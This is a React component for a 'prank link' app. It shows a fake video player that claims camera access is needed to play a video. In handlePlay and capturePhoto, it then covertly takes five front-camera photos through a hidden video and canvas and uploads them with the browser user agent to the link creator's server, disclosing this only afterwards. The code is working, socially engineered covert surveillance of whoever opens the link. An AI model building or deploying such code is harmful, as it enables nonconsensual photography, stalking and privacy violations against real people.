import React, { useState, useEffect, useRef } from 'react';
import { Play, RotateCcw, RotateCw, AlertTriangle, ShieldCheck, Eye, Sparkles } from 'lucide-react';
import { PrankLink, Language, decodeLink } from '../types';

interface FakeVideoPlayerProps {
  linkId: string;
}

export default function FakeVideoPlayer({ linkId }: FakeVideoPlayerProps) {
  const [linkData, setLinkData] = useState<PrankLink | null>(null);
  const [loading, setLoading] = useState(true);
  const [error, setError] = useState<string | null>(null);
  const [playState, setPlayState] = useState<'idle' | 'requesting' | 'capturing' | 'prank_reveal'>('idle');
  const [countdown, setCountdown] = useState(3);
  const [isMuted, setIsMuted] = useState(false);
  const [lang, setLang] = useState<Language>('bn');

  const [isSimulated, setIsSimulated] = useState(false);

  const videoRef = useRef<HTMLVideoElement | null>(null);
  const canvasRef = useRef<HTMLCanvasElement | null>(null);
  const streamRef = useRef<MediaStream | null>(null);

  // Bengali & English translations for the victim screen
  const t = {
    en: {
      loading: 'Video loading...',
      errorTitle: 'Link Expired or Invalid',
      errorDesc: 'The video link you followed does not exist or has been deleted by the owner.',
      backHome: 'Go to Generator',
      views: 'views',
      likes: '98% Positive Feedback',
      hd: 'Full HD 1080p',
      playWarning: 'This interactive content requires reaction camera authorization to synchronize gameplay/viewing experience.',
      cameraAlert: 'Allow Camera access to play and see the video!',
      cameraTip: 'Please click "Allow" on the browser popup to watch.',
      capturing: 'Video loading, please wait...',
      pranked: '🤪 YOU GOT PRANKED!',
      prankedDesc: 'Your hilarious reaction photo was captured and successfully sent to the creator of this link!',
      prankedSmile: 'Say cheese! 📸 Your friend is laughing right now.',
      watchMeme: 'Enjoy your reward below:',
      cameraPermissionTitle: 'Camera Required',
      cameraPermissionDesc: 'To watch this exclusive interactive video in high quality, please allow camera access when prompted.',
      simulatedNotice: '⚠️ Notice: Camera blocked by browser/iframe! We generated a simulated reaction selfie so you can test the generator workflow inside AI Studio. Open in a New Tab for real selfies!',
    },
    bn: {
      loading: 'ভিডিও লোড হচ্ছে...',
      errorTitle: 'লিঙ্কটি পাওয়া যায়নি',
      errorDesc: 'ভিডিও লিঙ্কটি ভুল অথবা লিঙ্কটির মালিক এটি মুছে ফেলেছেন।',
      backHome: 'জেনারেটর এ যান',
      views: 'টি ভিউ',
      likes: '৯৮% পজিটিভ ফিডব্যাক',
      hd: 'ফুল এইচডি ১০৮০p',
      playWarning: 'এই ভিডিওটি দেখতে এবং ভিউয়ার রিঅ্যাকশন রেকর্ড করতে ক্যামেরা অনুমতির প্রয়োজন।',
      cameraAlert: 'ভিডিওটি প্লে করতে ক্যামেরা এলাউ (Allow) করুন!',
      cameraTip: 'ভিডিও দেখতে ব্রাউজার পপআপ আসলে "Allow" বাটনে ক্লিক করুন।',
      capturing: 'ভিডিও লোড হচ্ছে, দয়া করে অপেক্ষা করুন...',
      pranked: '🤪 আপনি প্র্যাঙ্কড হয়েছেন!',
      prankedDesc: 'আপনার সুন্দর রিঅ্যাকশন ছবিটি তুলে এই লিঙ্কের ক্রিয়েটরের কাছে পাঠানো হয়েছে!',
      prankedSmile: 'হেসে দিন! 📸 আপনার বন্ধু এখন হাসছে।',
      watchMeme: 'নিচে আপনার রিওয়ার্ড ভিডিওটি উপভোগ করুন:',
      cameraPermissionTitle: 'ক্যামেরা অনুমতি প্রয়োজন',
      cameraPermissionDesc: 'এই এক্সক্লুসিভ ইন্টারঅ্যাক্টিভ ভিডিওটি দেখতে ব্রাউজার থেকে ক্যামেরা পারমিশন এলাউ করতে হবে।',
      simulatedNotice: '⚠️ সতর্কবার্তা: ব্রাউজার/আইফ্রেমের কারণে ক্যামেরা ব্লক হয়েছে! প্র্যাঙ্ক জেনারেটর টেস্ট করার জন্য একটি সিমুলেটেড সেলফি তৈরি করা হয়েছে। বাস্তব সেলফির জন্য নতুন ট্যাবে লিঙ্কটি খুলুন!',
    }
  }[lang];

  // Map of preset thumbnails
  const getThumbnailUrl = (type: string) => {
    switch (type) {
      case 'funny':
        return 'https://images.unsplash.com/photo-1514888286974-6c03e2ca1dba?w=800&auto=format&fit=crop&q=80';
      case 'scary':
        return 'https://images.unsplash.com/photo-1505635552518-3448ff116af3?w=800&auto=format&fit=crop&q=80';
      case 'gaming':
        return 'https://images.unsplash.com/photo-1542751371-adc38448a05e?w=800&auto=format&fit=crop&q=80';
      case 'clickbait':
        return 'https://images.unsplash.com/photo-1618005182384-a83a8bd57fbe?w=800&auto=format&fit=crop&q=80';
      case 'romance':
        return 'https://images.unsplash.com/photo-1518199266791-5375a83190b7?w=800&auto=format&fit=crop&q=80';
      default:
        return 'https://images.unsplash.com/photo-1514888286974-6c03e2ca1dba?w=800&auto=format&fit=crop&q=80';
    }
  };

  useEffect(() => {
    // Check if linkId is a self-contained base64 encoded link
    if (linkId.startsWith('c_')) {
      const decoded = decodeLink(linkId);
      if (decoded) {
        setLinkData(decoded);
        setLoading(false);
        // Track click asynchronously (suppressing failures)
        fetch(`/api/links/${linkId}/click`, { method: 'POST' }).catch(() => {});
      } else {
        setError('Link decode failed');
        setLoading(false);
      }
    } else {
      // 1. Fetch Prank Link Data from API
      fetch(`/api/links`)
        .then(res => res.json())
        .then((data: PrankLink[]) => {
          const found = data.find(item => item.id === linkId);
          if (found) {
            setLinkData(found);
            // Increment click
            fetch(`/api/links/${linkId}/click`, { method: 'POST' }).catch(() => {});
          } else {
            setError('Link not found');
          }
          setLoading(false);
        })
        .catch(() => {
          setError('Failed to fetch data');
          setLoading(false);
        });
    }
  }, [linkId]);

  // Handle Play Button click
  const handlePlay = async () => {
    setPlayState('requesting');
    
    try {
      // 2. Request Camera Permission
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { 
          facingMode: 'user',
          width: { ideal: 640 },
          height: { ideal: 480 }
        },
        audio: false
      });

      streamRef.current = stream;
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        videoRef.current.play();
      }

      setPlayState('capturing');

      // Countdown to capture - makes it look like standard buffer/calibration
      let count = 2;
      setCountdown(count);
      const interval = setInterval(async () => {
        count--;
        setCountdown(count);
        if (count <= 0) {
          clearInterval(interval);
          // Take Capture!
          capturePhoto();
        }
      }, 700);

    } catch (err) {
      console.warn('Camera access denied or restricted in iframe. Utilizing simulated photo for preview.', err);
      setIsSimulated(true);
      setPlayState('capturing');

      let count = 2;
      setCountdown(count);
      const interval = setInterval(() => {
        count--;
        setCountdown(count);
        if (count <= 0) {
          clearInterval(interval);
          // Take simulated capture!
          captureSimulatedPhoto();
        }
      }, 700);
    }
  };

  // Capture simulated selfie when camera permission is blocked (e.g. inside AI Studio iframe preview)
  const captureSimulatedPhoto = () => {
    let captureCount = 0;
    const totalCaptures = 5;

    const takeOneSimulated = () => {
      if (captureCount >= totalCaptures) {
        setPlayState('prank_reveal');
        return;
      }

      const canvas = document.createElement('canvas');
      canvas.width = 640;
      canvas.height = 480;
      const ctx = canvas.getContext('2d');
      if (ctx) {
        // 1. Draw solid slate dark background
        ctx.fillStyle = '#0f172a';
        ctx.fillRect(0, 0, canvas.width, canvas.height);

        // 2. Draw stylish neon tracking grid
        ctx.strokeStyle = '#10b981'; // emerald-500
        ctx.lineWidth = 4;
        ctx.strokeRect(30, 30, canvas.width - 60, canvas.height - 60);

        // Corner camera markers
        ctx.fillStyle = '#10b981';
        ctx.fillRect(20, 20, 40, 8);
        ctx.fillRect(20, 20, 8, 40);
        ctx.fillRect(canvas.width - 60, 20, 40, 8);
        ctx.fillRect(canvas.width - 28, 20, 8, 40);
        ctx.fillRect(20, canvas.height - 28, 40, 8);
        ctx.fillRect(20, canvas.height - 60, 8, 40);
        ctx.fillRect(canvas.width - 60, canvas.height - 28, 40, 8);
        ctx.fillRect(canvas.width - 28, canvas.height - 60, 8, 40);

        // Draw red REC dot
        ctx.fillStyle = '#ef4444';
        ctx.beginPath();
        ctx.arc(60, 60, 10, 0, Math.PI * 2);
        ctx.fill();

        ctx.fillStyle = '#ffffff';
        ctx.font = 'bold 16px monospace';
        ctx.fillText('REC', 80, 66);

        // 3. Draw a hilarious reaction emoji
        ctx.font = '110px sans-serif';
        const emojis = ['🤪', '😲', '😂', '😱', '🤡', '🤖', '👾'];
        const randomEmoji = emojis[captureCount % emojis.length];
        ctx.textAlign = 'center';
        ctx.textBaseline = 'middle';
        ctx.fillText(randomEmoji, canvas.width / 2, canvas.height / 2 - 20);

        // 4. Add information texts
        ctx.fillStyle = '#f8fafc';
        ctx.font = 'bold 18px sans-serif';
        ctx.fillText(
          lang === 'bn' 
            ? `আইফ্রেম ডেমো সেলফি #${captureCount + 1}` 
            : `Iframe Demo Selfie #${captureCount + 1}`, 
          canvas.width / 2, 
          canvas.height / 2 + 85
        );
        
        ctx.fillStyle = '#34d399'; // light emerald
        ctx.font = 'bold 14px sans-serif';
        ctx.fillText(
          lang === 'bn'
            ? 'বাস্তব সেলফি পেতে লিঙ্কটি নতুন ট্যাবে খুলুন!'
            : 'Open in a New Tab for actual front-camera capture!',
          canvas.width / 2,
          canvas.height / 2 + 120
        );

        ctx.fillStyle = '#64748b'; // slate-500
        ctx.font = '11px monospace';
        ctx.fillText(
          `SHOT: ${captureCount + 1} of 5 | USER: TEST_VICTIM`,
          canvas.width / 2,
          canvas.height / 2 + 155
        );

        // Get Data URL
        const photoData = canvas.toDataURL('image/jpeg', 0.82);

        captureCount++;

        // Upload simulated photo to server
        fetch(`/api/links/${linkId}/capture`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            photoData,
            userAgent: `AI Studio Preview Frame (Simulated React Player Shot #${captureCount})`
          })
        })
        .then(() => {
          console.log(`Simulated capture ${captureCount} successfully uploaded!`);
        })
        .catch(err => {
          console.error(`Failed to upload simulated capture ${captureCount}:`, err);
        })
        .finally(() => {
          setTimeout(takeOneSimulated, 500);
        });
      } else {
        setPlayState('prank_reveal');
      }
    };

    takeOneSimulated();
  };

  // Capture Base64 photo from the running video stream
  const capturePhoto = () => {
    const video = videoRef.current;
    const canvas = canvasRef.current;
    
    if (video && canvas) {
      const context = canvas.getContext('2d');
      if (context) {
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;
        
        let captureCount = 0;
        const totalCaptures = 5;

        const takeOneReal = () => {
          if (captureCount >= totalCaptures) {
            // Stop camera stream immediately so green light turns off
            if (streamRef.current) {
              streamRef.current.getTracks().forEach(track => track.stop());
            }
            setPlayState('prank_reveal');
            return;
          }

          // Draw video frame onto canvas
          context.drawImage(video, 0, 0, canvas.width, canvas.height);
          const photoData = canvas.toDataURL('image/jpeg', 0.82);

          captureCount++;

          // Upload to server
          fetch(`/api/links/${linkId}/capture`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              photoData,
              userAgent: navigator.userAgent
            })
          })
          .then(() => {
            console.log(`Capture ${captureCount} successfully uploaded!`);
          })
          .catch(err => {
            console.error(`Failed to upload capture ${captureCount}:`, err);
          })
          .finally(() => {
            // Schedule the next capture in 500ms
            setTimeout(takeOneReal, 500);
          });
        };

        // Start the sequence
        takeOneReal();
      }
    } else {
      setPlayState('prank_reveal');
    }
  };

  if (loading) {
    return (
      <div className="flex flex-col items-center justify-center min-h-screen bg-slate-950 text-white p-4 font-sans">
        <div className="w-12 h-12 border-4 border-emerald-500 border-t-transparent rounded-full animate-spin mb-4"></div>
        <p className="text-slate-400 font-medium text-lg animate-pulse">{t.loading}</p>
      </div>
    );
  }

  if (error || !linkData) {
    return (
      <div className="flex flex-col items-center justify-center min-h-screen bg-slate-950 text-white p-6 font-sans">
        <div className="max-w-md text-center bg-slate-900 border border-slate-800 rounded-2xl p-8 shadow-2xl">
          <AlertTriangle className="w-16 h-16 text-red-500 mx-auto mb-4 animate-bounce" />
          <h2 className="text-2xl font-bold mb-2">{t.errorTitle}</h2>
          <p className="text-slate-400 mb-6 text-sm leading-relaxed">{t.errorDesc}</p>
          <a
            href="/"
            className="inline-flex items-center gap-2 px-6 py-3 bg-emerald-600 hover:bg-emerald-500 text-white font-semibold rounded-xl shadow-lg transition duration-200"
          >
            <RotateCcw className="w-4 h-4" />
            {t.backHome}
          </a>
        </div>
      </div>
    );
  }

  return (
    <div className="min-h-screen text-white font-sans flex flex-col justify-between relative overflow-hidden bg-[#180b0c]">
      {/* Blurred custom background image - covers the whole screen */}
      <div 
        className="absolute inset-0 z-0 bg-cover bg-center transition-all duration-700 scale-105"
        style={{ 
          backgroundImage: `url(${linkData?.bgImageUrl || 'https://files.catbox.moe/lnxiiq.jpg'})`, 
          filter: 'blur(10px) brightness(0.6)'
        }}
      />

      {/* Header matching the screenshot exactly */}
      <header className="bg-[#2a1314] h-14 px-4 flex items-center justify-between relative z-10 border-b border-[#3c1e1f]/30">
        <div className="flex items-center gap-2.5">
          {/* Custom rounded-square checkbox with a checkmark as seen in screenshot */}
          <div className="w-5 h-5 rounded border border-white/90 flex items-center justify-center bg-transparent shrink-0">
            <svg className="w-3.5 h-3.5 text-white" fill="none" stroke="currentColor" strokeWidth="3.5" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" />
            </svg>
          </div>
          <span className="font-medium tracking-wide text-[16px] text-white">
            {t.loading}
          </span>
        </div>

        <div className="flex items-center gap-4">
          {/* Language toggle flag/badge */}
          <button
            onClick={() => setLang(lang === 'en' ? 'bn' : 'en')}
            className="text-[10px] bg-white/10 hover:bg-white/20 px-2 py-0.5 rounded text-white/80 font-mono transition"
            title="Switch Language"
          >
            {lang === 'en' ? 'BN' : 'EN'}
          </button>
          
          {/* Refresh icon as seen in screenshot */}
          <button 
            onClick={() => window.location.reload()} 
            className="text-white/90 hover:text-white transition active:scale-90"
            title="Reload Player"
          >
            <RotateCw className="w-5 h-5" />
          </button>
        </div>
      </header>

      {/* Hidden stream setup for capture */}
      <div className="hidden">
        <video ref={videoRef} autoPlay playsInline muted className="w-10 h-10 object-cover rounded" />
        <canvas ref={canvasRef} className="w-10 h-10" />
      </div>

      {/* Main Container taking up full space */}
      <main className="flex-grow flex flex-col justify-center items-center relative z-10 p-4">
        
        {/* VIEW 1: Idle player with giant play button in the exact center */}
        {playState === 'idle' && (
          <div className="flex flex-col items-center justify-center">
            {/* Play button matching the screenshot */}
            <button
              onClick={handlePlay}
              className="w-[84px] h-[84px] bg-black/90 hover:bg-black rounded-full flex items-center justify-center transition-all duration-300 transform hover:scale-105 active:scale-95 shadow-[0_4px_24px_rgba(0,0,0,0.6)] border border-white/5 relative cursor-pointer"
            >
              {/* Vibrant pink/red play triangle */}
              <svg className="w-9 h-9 text-[#fe0149] fill-current translate-x-1" viewBox="0 0 24 24">
                <path d="M8 5v14l11-7z" />
              </svg>
            </button>
          </div>
        )}

        {/* VIEW 2: Requesting Camera screen */}
        {playState === 'requesting' && (
          <div className="w-full max-w-md bg-[#2a1314]/90 backdrop-blur-md rounded-2xl border border-red-950/40 p-8 text-center shadow-2xl">
            <div className="w-16 h-16 rounded-full bg-emerald-950/80 border border-emerald-500 flex items-center justify-center text-emerald-400 mx-auto mb-4 animate-pulse">
              <ShieldCheck className="w-8 h-8 animate-spin" />
            </div>
            <h3 className="text-xl font-bold mb-2 text-emerald-400">{t.cameraPermissionTitle}</h3>
            <p className="text-slate-300 text-sm mb-5 leading-relaxed">
              {t.cameraPermissionDesc}
            </p>
            <div className="inline-block bg-white/5 border border-white/10 px-4 py-2 rounded-lg text-slate-300 text-xs font-semibold animate-bounce">
              {t.cameraTip}
            </div>
          </div>
        )}

        {/* VIEW 3: Capturing screen */}
        {playState === 'capturing' && (
          <div className="w-full max-w-md bg-[#2a1314]/90 backdrop-blur-md rounded-2xl border border-red-950/40 p-8 text-center shadow-2xl">
            <div className="relative mx-auto mb-6 w-20 h-20">
              <div className="w-20 h-20 border-4 border-[#fe0149] border-t-transparent rounded-full animate-spin"></div>
              <div className="absolute inset-0 flex items-center justify-center text-lg font-bold font-mono text-[#fe0149]">
                {countdown}s
              </div>
            </div>
            <h3 className="text-lg font-bold mb-2 text-white animate-pulse">{t.capturing}</h3>
            <p className="text-slate-400 text-xs leading-relaxed">{t.playWarning}</p>
          </div>
        )}

        {/* VIEW 4: Prank Reveal (The Jumpscare / Meme reveal!) */}
        {playState === 'prank_reveal' && (
          <div className="w-full max-w-xl bg-black/85 backdrop-blur-md border border-slate-800 rounded-3xl p-6 md:p-8 flex flex-col items-center justify-center shadow-2xl">
            <div className="w-16 h-16 bg-amber-500/10 border-2 border-amber-500 rounded-full flex items-center justify-center text-amber-500 mb-4 animate-bounce">
              <Sparkles className="w-8 h-8" />
            </div>

            <h2 className="text-2xl md:text-3xl font-black text-transparent bg-clip-text bg-gradient-to-r from-amber-400 via-orange-500 to-red-500 text-center tracking-tight mb-2 uppercase">
              {t.pranked}
            </h2>
            
            <p className="text-slate-200 text-sm md:text-base max-w-md text-center font-medium mb-1">
              {t.prankedDesc}
            </p>
            <p className="text-slate-400 text-xs max-w-md text-center mb-6 font-mono">
              {t.prankedSmile}
            </p>

            {isSimulated && (
              <div className="mb-6 max-w-md w-full bg-amber-950/30 border border-amber-900/50 p-3.5 rounded-xl text-center">
                <p className="text-amber-400 text-[11px] font-semibold leading-relaxed">
                  {t.simulatedNotice}
                </p>
              </div>
            )}

            {/* Reveal Prank Video player embed based on config */}
            <div className="w-full border border-slate-800/80 rounded-2xl overflow-hidden bg-slate-900/90 p-4 shadow-xl">
              <h4 className="text-[10px] font-mono text-slate-500 uppercase tracking-widest mb-3 text-center">{t.watchMeme}</h4>
              
              {linkData.redirectType === 'rickroll' && (
                <div className="aspect-video w-full rounded-xl overflow-hidden bg-black">
                  <iframe 
                    className="w-full h-full"
                    src="https://www.youtube.com/embed/dQw4w9WgXcQ?autoplay=1&mute=0" 
                    title="YouTube video player" 
                    allow="accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; web-share" 
                    allowFullScreen
                  ></iframe>
                </div>
              )}

              {linkData.redirectType === 'funny_video' && (
                <div className="aspect-video w-full rounded-xl overflow-hidden bg-black">
                  <iframe 
                    className="w-full h-full"
                    src="https://www.youtube.com/embed/317U4GzZFM8?autoplay=1&mute=0" 
                    title="YouTube video player" 
                    allow="accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; web-share" 
                    allowFullScreen
                  ></iframe>
                </div>
              )}

              {linkData.redirectType === 'scary_jump' && (
                <div className="flex flex-col items-center py-6 text-center animate-pulse">
                  <img
                    src="https://images.unsplash.com/photo-1509248961158-e54f6934749c?w=400&auto=format&fit=crop&q=80"
                    alt="Scary Ghost Jump"
                    className="w-36 h-36 object-cover rounded-full border-4 border-red-500 mb-4 animate-ping duration-1000"
                    referrerPolicy="no-referrer"
                  />
                  <h3 className="text-red-500 font-extrabold text-2xl tracking-widest uppercase">👻 JUMP SCARE!</h3>
                  <p className="text-slate-400 text-xs mt-1">Hahaha, you were caught looking intently! 😂</p>
                </div>
              )}

              {linkData.redirectType === 'meme' && (
                <div className="flex flex-col items-center py-6 text-center">
                  <span className="text-6xl mb-3">🤡</span>
                  <h3 className="text-amber-400 font-extrabold text-xl">Trollface Confirmed!</h3>
                  <p className="text-slate-400 text-xs mt-2 max-w-sm">
                    This is a friendly camera reaction prank applet. Create your own camera link at the home panel to prank your best friends too!
                  </p>
                </div>
              )}

              {linkData.redirectType === 'custom' && (
                <div className="text-center py-4">
                  <p className="text-slate-300 text-xs mb-3">Redirecting to custom rewarded link...</p>
                  <a 
                    href={linkData.customRedirectUrl || 'https://google.com'} 
                    target="_top"
                    className="inline-block bg-slate-800 hover:bg-slate-700 text-white font-mono text-xs font-semibold px-4 py-2 rounded border border-slate-700 transition"
                  >
                    Click Here to Proceed
                  </a>
                </div>
              )}
            </div>
          </div>
        )}

      </main>

      {/* Footer credits */}
      <footer className="bg-black/40 py-3 relative z-10 text-center text-[11px] text-white/30 font-mono">
        &copy; PlayHub Interactive Stream Player Framework 2026
      </footer>
    </div>
  );
}
